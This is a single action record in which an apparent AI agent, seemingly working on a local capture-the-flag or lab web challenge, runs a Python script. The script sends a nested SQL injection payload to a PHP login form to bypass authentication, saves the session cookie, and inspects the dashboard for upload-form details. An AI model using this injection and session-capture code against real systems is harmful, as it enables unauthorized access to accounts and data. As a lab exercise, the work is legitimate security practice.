# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse, http.cookiejar\n# login with nested injection, get session, view dashboard for upload form details\nu='xxx\\' UNION SELECT \"admin\\' OR password=MD5(\\'zzz\\\")#'\npw='zzz'\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\ndata=urllib.parse.urlencode({'username':u,'password':pw,'submit':'submit'}).encode()\nb=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\nprint('login:',b)\nr=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\nd=r.read().decode()\nprint('DASH len',len(d))\nopen('/tmp/dash.html','w').write(d)\nsess=[c.value for c in cj if c.name=='PHPSESSID'][0]\nopen('/tmp/session.txt','w').write(sess)\nprint('session saved',sess)\nEOF\ngrep -iE 'form|upload|action|enctype|input|file' /tmp/dash.html | head -30","timeout":60},"identifier":"get_session_dashboard"}
```

